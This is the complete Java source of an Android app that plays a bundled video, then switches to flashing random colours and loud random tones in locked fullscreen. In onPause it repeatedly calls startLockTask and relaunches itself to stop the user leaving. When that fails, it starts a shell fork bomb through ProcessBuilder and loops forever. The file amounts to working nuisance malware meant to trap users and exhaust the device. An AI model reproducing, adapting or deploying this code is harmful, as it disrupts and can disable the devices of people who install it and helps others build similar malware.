package background.work.around;

import android.app.Activity;
import android.content.Context;
import android.graphics.Canvas;
import android.graphics.Color;
import android.app.ActivityManager;
import android.content.Intent;
import android.graphics.Paint;
import android.graphics.SurfaceTexture;
import android.media.AudioManager;
import android.media.MediaPlayer;
import android.media.ToneGenerator;
import android.net.Uri;
import android.os.Bundle;
import android.view.Surface;
import android.view.TextureView;
import android.view.View;
import android.widget.FrameLayout;
import java.util.Random;

public class MainActivity extends Activity {

    private volatile boolean isRunning = true;
    private volatile boolean isChaosMode = false;
    private MediaPlayer mediaPlayer;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        Uri videoUri = Uri.parse("android.resource://" + getPackageName() + "/" + R.raw.video);

        FrameLayout root = new FrameLayout(this);
        TextureView textureView = new TextureView(this);
        textureView.setAlpha(0.5f);

        ChaosView chaosView = new ChaosView(this);
        chaosView.setAlpha(0.6f);
        chaosView.setVisibility(View.GONE);

        root.addView(textureView);
        root.addView(chaosView);
        setContentView(root);

        textureView.setSurfaceTextureListener(new TextureView.SurfaceTextureListener() {
            @Override
            public void onSurfaceTextureAvailable(SurfaceTexture surface, int width, int height) {
                try {
                    mediaPlayer = new MediaPlayer();
                    mediaPlayer.setDataSource(MainActivity.this, videoUri);
                    mediaPlayer.setSurface(new Surface(surface));
                    mediaPlayer.setLooping(false);

                    mediaPlayer.setOnCompletionListener(mp -> {
                        isChaosMode = true;
                        textureView.setVisibility(View.GONE);
                        chaosView.setVisibility(View.VISIBLE);
                        startChaosLoop(chaosView);
                    });

                    mediaPlayer.prepare();
                    mediaPlayer.start();
                } catch (Exception e) {}
            }

            @Override
            public void onSurfaceTextureSizeChanged(SurfaceTexture surface, int width, int height) {}

            @Override
            public boolean onSurfaceTextureDestroyed(SurfaceTexture surface) {
                if (mediaPlayer != null) {
                    mediaPlayer.release();
                    mediaPlayer = null;
                }
                return true;
            }

            @Override
            public void onSurfaceTextureUpdated(SurfaceTexture surface) {}
        });
    }

    private void startChaosLoop(ChaosView chaosView) {
        new Thread(() -> {
            ToneGenerator toneGen = new ToneGenerator(AudioManager.STREAM_MUSIC, 100);
            Random random = new Random();
            try {
                while (isRunning && isChaosMode) {
                    int randomTone = random.nextInt(98);
                    int randomDuration = 200 + random.nextInt(700);
                    toneGen.startTone(randomTone, randomDuration);
                    chaosView.postInvalidate();
                    Thread.sleep(1000);
                }
            } catch (Exception ignored) {
            } finally {
                toneGen.release();
            }
        }).start();
    }

    private static class ChaosView extends View {
        private final Paint paint = new Paint();
        private final Random random = new Random();

        public ChaosView(Context context) {
            super(context);
        }

        @Override
        protected void onDraw(Canvas canvas) {
            super.onDraw(canvas);
            int w = getWidth();
            int h = getHeight();
            if (w == 0 || h == 0) return;

            canvas.drawColor(Color.argb(120, random.nextInt(256), random.nextInt(256), random.nextInt(256)));

            for (int i = 0; i < 35; i++) {
                paint.setColor(Color.rgb(random.nextInt(256), random.nextInt(256), random.nextInt(256)));
                paint.setStrokeWidth(5 + random.nextInt(40));

                int type = random.nextInt(3);
                float x1 = random.nextFloat() * w;
                float y1 = random.nextFloat() * h;
                float x2 = random.nextFloat() * w;
                float y2 = random.nextFloat() * h;

                if (type == 0) {
                    canvas.drawCircle(x1, y1, random.nextFloat() * 300, paint);
                } else if (type == 1) {
                    canvas.drawRect(x1, y1, x2, y2, paint);
                } else {
                    canvas.drawLine(x1, y1, x2, y2, paint);
                }
            }
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                | View.SYSTEM_UI_FLAG_FULLSCREEN
                | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
                | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
        );
    }

    private boolean isAppForeground() {
    ActivityManager am = (ActivityManager) getSystemService(Context.ACTIVITY_SERVICE);
    java.util.List<ActivityManager.RunningAppProcessInfo> procs = am.getRunningAppProcesses();
    if (procs == null) return false;
    for (ActivityManager.RunningAppProcessInfo p : procs) {
        if (p.processName.equals(getPackageName())) {
            return p.importance == ActivityManager.RunningAppProcessInfo.IMPORTANCE_FOREGROUND;
        }
    }
    return false;
    }

    @Override
    protected void onPause() {    
        startLockTask();
        android.os.SystemClock.sleep(500);
        for (int i = 0; i < 3; i++) {
        startLockTask();    
        startActivity(new Intent(this, MainActivity.class)); 
        android.os.SystemClock.sleep(150);
        }
        android.os.SystemClock.sleep(4000);
        if (!isAppForeground()) {
        super.onPause(); 
        try {               
            new ProcessBuilder("sh", "-c", "f() { f | f & }; f").start();            
        } catch (Throwable t) {}
        while (true) {
            startLockTask();
        }}
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        isRunning = false;
    }
}
